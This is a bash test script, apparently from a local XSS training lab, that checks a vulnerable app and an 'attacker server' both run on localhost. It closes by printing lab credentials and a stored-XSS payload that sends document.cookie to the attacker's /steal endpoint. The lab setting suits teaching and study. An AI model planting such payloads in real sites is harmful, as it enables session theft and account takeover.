#!/bin/bash

echo "🧪 Probando el flujo del laboratorio..."
echo ""

# Test 1: Verificar que los servidores están corriendo
echo "1️⃣  Verificando servidores..."
if curl -s http://localhost:3000 > /dev/null; then
    echo "✅ App vulnerable (3000) - OK"
else
    echo "❌ App vulnerable (3000) - FALLO"
fi

if curl -s http://localhost:4000/panel.html > /dev/null; then
    echo "✅ Servidor atacante (4000) - OK"
else
    echo "❌ Servidor atacante (4000) - FALLO"
fi

echo ""
echo "2️⃣  Probando endpoint de robo de cookies..."

# Test 2: Probar endpoint de robo
RESPONSE=$(curl -s -X POST http://localhost:4000/steal \
  -H "Content-Type: application/json" \
  -d '{"cookie":"test-cookie=abc123","url":"http://test.com"}')

echo "Response: $RESPONSE"

echo ""
echo "3️⃣  Verificando cookies robadas..."

# Test 3: Ver cookies robadas
STOLEN=$(curl -s http://localhost:4000/api/stolen)
echo "$STOLEN" | grep -q "test-cookie" && echo "✅ Cookie capturada correctamente!" || echo "❌ Cookie NO capturada"

echo ""
echo "📊 Resumen:"
echo "- Si todo está ✅, el sistema funciona"
echo "- Ahora prueba manualmente en el navegador"
echo ""
echo "🎯 Pasos siguientes:"
echo "1. Ve a http://localhost:3000"
echo "2. Inicia sesión (admin:admin123)"
echo "3. Ve a Comentarios"
echo "4. Pega este payload:"
echo ""
echo '<script>fetch("http://localhost:4000/steal",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({cookie:document.cookie,url:window.location.href})})</script>'
echo ""
echo "5. Abre http://localhost:4000/panel.html en otra pestaña"
echo "6. Deberías ver tu cookie aparecer!"
